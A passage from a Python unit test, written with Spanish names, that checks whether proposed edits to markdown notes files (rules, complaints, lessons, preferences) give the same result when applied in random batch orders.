            'regla': entrada(agregar('- Guardar antes de cerrar. ' + 'Y anotarlo en la bitácora, con su fecha y su porqué. ' * 4 + 'Fin.', reglas)),
            'otra-regla': entrada(agregar('- Contar las pruebas.', reglas), agregar('- Botones grandes.', quejas, seccion='Entrega')),
            'seccion': entrada(agregar('- Letra de 16.', quejas, seccion='Teléfono de prueba', nueva=True)),
            'en-la-misma': entrada(agregar('- Con una mano.', quejas, seccion='Teléfono de prueba', nueva=True)),
            'uno': entrada(solucion(1, sintoma='No abre el puerto')), 'dos': entrada(solucion(2, 'Red', 'Se corta')),
            'leccion': leccion('- La primera.'), 'otra-leccion': leccion('- La segunda.'),
            'gusto': entrada(agregar('- Que todo se lea en el teléfono.', 'piloto\\preferencias.md')),
            'medir': entrada(agregar('- Medir dos semanas.', 'EXPERIMENTOS.md'), agregar('- Guardar antes de cerrar.', 'BRIEFING.md')),
        }

        def base_limpia():
            shutil.rmtree(self.bt)
            shutil.copytree(os.path.join(TALLER.name, 'Atlas'), self.bt)
            self.nueva_salida()

        def todo():
            return {k: sorted(v.split(b'\n')) for k, v in foto(self.bt).items() if k.endswith('.md')}

        base_limpia()
        e = self.con_texto(propuestas)
        self.preparado(e)
        self.aplicar()
        una = todo()
        self.assertIn(b'- La segunda.', una['lecciones\\tienda.md'])
        azar = random.Random(1)
        for _ in range(4):
            base_limpia()
            orden = azar.sample(list(e), len(e))
            while orden:
                k = azar.choice([1, 2, 4])
                self.preparado(e, *self.pedidas({q: e[q] for q in orden[:k]}))
                self.aplicar()
                orden = orden[k:]
            self.assertEqual(todo(), una)


if __name__ == '__main__':
    unittest.main(verbosity=1)
